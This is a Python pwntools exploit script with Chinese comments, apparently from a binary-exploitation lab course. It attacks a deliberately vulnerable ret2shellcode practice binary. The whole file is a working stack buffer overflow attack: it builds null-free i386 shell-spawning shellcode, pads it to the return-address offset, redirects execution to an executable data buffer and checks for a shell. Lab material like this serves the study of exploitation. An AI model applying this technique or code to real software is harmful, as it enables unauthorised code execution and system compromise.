#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CLS-02 ret2shellcode 利用脚本
=============================
思路：
  1. 目标为 make 生成的 ret2shellcode_rwx（数据段 PT_LOAD 已被 make_rwx.py
     提升为 RWE），No PIE 使 buf2 地址固定；
  2. cyclic 自检返回地址偏移；
  3. 生成 pwntools i386 sh() shellcode，断言其不含 '\0'（strncpy 遇 0 截断）
     且长度小于 strncpy 复制上限 100；
  4. payload = shellcode.ljust(108) + p32(buf2)：gets 读入栈，strncpy 把
     shellcode 复制进可执行的 buf2，main 返回时 EIP=buf2 执行 shellcode。
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent.parent / "common"))
import pwnkit                                        # noqa: E402
from pwn import p32, asm, shellcraft, log            # noqa: E402

HERE = Path(__file__).resolve().parent
BINARY = str(HERE / "ret2shellcode_rwx")


def main() -> int:
    elf = pwnkit.setup(BINARY)
    pwnkit.assert_offset(BINARY, pwnkit.CANONICAL_OFFSET)

    buf2_addr = elf.symbols["buf2"]
    log.info(f"buf2 动态解析地址 = {buf2_addr:#x}")

    shellcode = asm(shellcraft.sh())
    assert b"\x00" not in shellcode, "shellcode 含空字节，会被 strncpy 截断"
    assert len(shellcode) < 0x64, "shellcode 超过 strncpy 复制上限 100"
    log.info(f"shellcode 长度 = {len(shellcode)} 字节，无空字节")

    payload = shellcode.ljust(pwnkit.CANONICAL_OFFSET, b"A") + p32(buf2_addr)

    io = pwnkit.start(BINARY)
    io.sendline(payload)
    io.recvline()                       # 消费 buf2 地址回显

    ok, data = pwnkit.check_shell(io)
    print(data.decode("utf-8", "replace"))
    pwnkit.save_evidence(__file__, f"run_{pwnkit.stamp()}.log",
                         data.decode("utf-8", "replace"))

    if ok:
        log.success("ret2shellcode 成功在可执行数据区拿到 shell")
        return 0
    log.failure("ret2shellcode 利用失败")
    return 1


if __name__ == "__main__":
    sys.exit(main())
